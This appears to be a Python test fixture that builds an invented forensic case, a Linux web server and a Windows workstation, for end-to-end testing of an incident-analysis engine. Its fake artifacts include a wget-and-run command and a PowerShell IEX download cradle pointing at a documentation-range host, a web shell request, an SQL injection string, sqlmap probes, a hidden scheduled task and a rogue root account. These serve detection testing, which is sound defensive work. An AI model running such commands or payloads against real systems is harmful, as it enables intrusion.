"""Build a small, invented case the whole pipeline can run over, with no real evidence.

    python tests/synthetic_case.py <case folder>

writes into an empty folder (or a new one):

    HOST-01_uac.tar.gz      a UAC collection of a Linux web server
    HOST-02_kape/C/...      a KAPE collection of a Windows workstation, as a folder

Every name, account and address is invented: `example.local`, `jdoe`, private
ranges for the organisation and the RFC 5737 documentation ranges for the
internet. Only artifacts read by the engine's own Python are included, so the run
needs none of the downloaded tools: what `aeng setup` fetches is absent in CI.
HOST-02's `Users` folder holds no .lnk, Jump List or NTUSER.DAT, so the parsers
whose tool reads those are skipped, not in error, with no tool installed (AE-136).

The story is small and every part of it lands in a table a test can name: an SSH
brute force on HOST-01 that ends in a login (`art_log_auth`, the lateral graph), a
scanner in its access log (`art_web_access`, `alert_web`, `web_metrics.html`), a
download, a run and a history wipe in root's shell history (`art_shell_history`),
a second UID 0 account (`art_users`), and on HOST-02 a hidden scheduled task
running a program from a staging folder (`art_tasks`) and a download cradle in
jdoe's PowerShell history (`art_consolehost`).

`tests/test_end_to_end.py` builds it in a temporary folder and runs `aeng run` over it.
"""
from __future__ import annotations

import io
import sys
import tarfile
from pathlib import Path

LINUX_HOST = "HOST-01"
WINDOWS_HOST = "HOST-02"
ATTACKER = "203.0.113.50"       # RFC 5737
ADMIN = "10.0.0.5"
DAY = "14/Mar/2026"

_PASSWD = """\
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
jdoe:x:1000:1000:John Doe:/home/jdoe:/bin/bash
toor:x:0:0::/root:/bin/bash
"""

_GROUP = """\
root:x:0:
sudo:x:27:jdoe
www-data:x:33:
jdoe:x:1000:
"""

_ROOT_HISTORY = """\
ls -la /var/www/html
cd /tmp
wget http://203.0.113.50/x.sh -O /tmp/.x.sh
chmod +x /tmp/.x.sh
/tmp/.x.sh
history -c
"""

_JDOE_HISTORY = """\
sudo systemctl status apache2
tail -n 50 /var/log/apache2/access.log
"""

_PS_HISTORY = (
    "Get-ChildItem C:\\Users\\jdoe\\Documents\n"
    "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/a.ps1')\n"
    "Get-Process\n"
)

_TASK = r"""<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Date>2026-03-14T02:25:00</Date>
    <Author>EXAMPLE\jdoe</Author>
  </RegistrationInfo>
  <Triggers>
    <LogonTrigger><Enabled>true</Enabled></LogonTrigger>
  </Triggers>
  <Principals>
    <Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal>
  </Principals>
  <Settings>
    <Hidden>true</Hidden>
    <Enabled>true</Enabled>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>C:\Users\Public\updater.exe</Command>
      <Arguments>-silent</Arguments>
    </Exec>
  </Actions>
</Task>
"""


def _auth_log() -> str:
    lines = []
    for n in range(8):
        lines.append(f"Mar 14 02:1{n}:0{n} {LINUX_HOST} sshd[{4100 + n}]: Failed password for "
                     f"root from {ATTACKER} port {50100 + n} ssh2")
    lines.append(f"Mar 14 02:19:30 {LINUX_HOST} sshd[4120]: Accepted password for root from "
                 f"{ATTACKER} port 50200 ssh2")
    lines.append(f"Mar 14 09:00:01 {LINUX_HOST} sshd[5001]: Accepted publickey for jdoe from "
                 f"{ADMIN} port 51000 ssh2: RSA SHA256:AAAAexampleexampleexample")
    lines.append(f"Mar 14 09:00:05 {LINUX_HOST} sudo:     jdoe : TTY=pts/0 ; PWD=/home/jdoe ; "
                 "USER=root ; COMMAND=/usr/bin/systemctl status apache2")
    return "\n".join(lines) + "\n"


def _access_log() -> str:
    def req(ip: str, hh: int, mm: int, method: str, path: str, status: int,
            agent: str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)") -> str:
        return (f'{ip} - - [{DAY}:{hh:02d}:{mm:02d}:00 +0000] "{method} {path} HTTP/1.1" '
                f'{status} 512 "-" "{agent}"')

    lines = [req("198.51.100.20", 8, m, "GET", "/index.html", 200) for m in range(10)]
    lines += [req(ATTACKER, 1, m % 60, "GET", f"/admin{m}.php", 404, "sqlmap/1.7") for m in range(60)]
    lines.append(req(ATTACKER, 2, 30, "GET", "/uploads/shell.php?cmd=id", 200))
    lines.append(req(ATTACKER, 2, 31, "GET", "/index.php?id=1%27%20OR%201=1--", 200))
    return "\n".join(lines) + "\n"


def _uac_members() -> dict[str, str]:
    r = "[root]"
    return {
        "uac.log": "UAC (Unix-like Artifacts Collector) synthetic run\n",
        f"{r}/etc/hostname": f"{LINUX_HOST}\n",
        f"{r}/etc/hosts": f"127.0.0.1 localhost\n10.0.0.11 {LINUX_HOST}.example.local\n",
        f"{r}/etc/passwd": _PASSWD,
        f"{r}/etc/group": _GROUP,
        f"{r}/root/.bash_history": _ROOT_HISTORY,
        f"{r}/home/jdoe/.bash_history": _JDOE_HISTORY,
        f"{r}/var/log/auth.log": _auth_log(),
        f"{r}/var/log/apache2/access.log": _access_log(),
    }


def build(case: Path) -> Path:
    """Write the synthetic case into `case` (created if missing; must be empty)."""
    case.mkdir(parents=True, exist_ok=True)
    if any(case.iterdir()):
        raise SystemExit(f"{case} is not empty")
    with tarfile.open(case / f"{LINUX_HOST}_uac.tar.gz", "w:gz") as tar:
        for name, text in _uac_members().items():
            data = text.encode("utf-8")
            info = tarfile.TarInfo(name)
            info.size, info.mtime, info.mode = len(data), 1773446400, 0o644
            tar.addfile(info, io.BytesIO(data))
    tasks = case / f"{WINDOWS_HOST}_kape" / "C" / "Windows" / "System32" / "Tasks"
    tasks.mkdir(parents=True)
    # As Windows writes them: UTF-16 with a byte order mark, CRLF.
    (tasks / "Updater").write_bytes(_TASK.replace("\n", "\r\n").encode("utf-16"))
    psrl = (case / f"{WINDOWS_HOST}_kape" / "C" / "Users" / "jdoe" / "AppData" / "Roaming"
            / "Microsoft" / "Windows" / "PowerShell" / "PSReadLine")
    psrl.mkdir(parents=True)
    (psrl / "ConsoleHost_history.txt").write_bytes(_PS_HISTORY.replace("\n", "\r\n").encode())
    return case


if __name__ == "__main__":
    if len(sys.argv) != 2:
        raise SystemExit(__doc__)
    print(build(Path(sys.argv[1])))
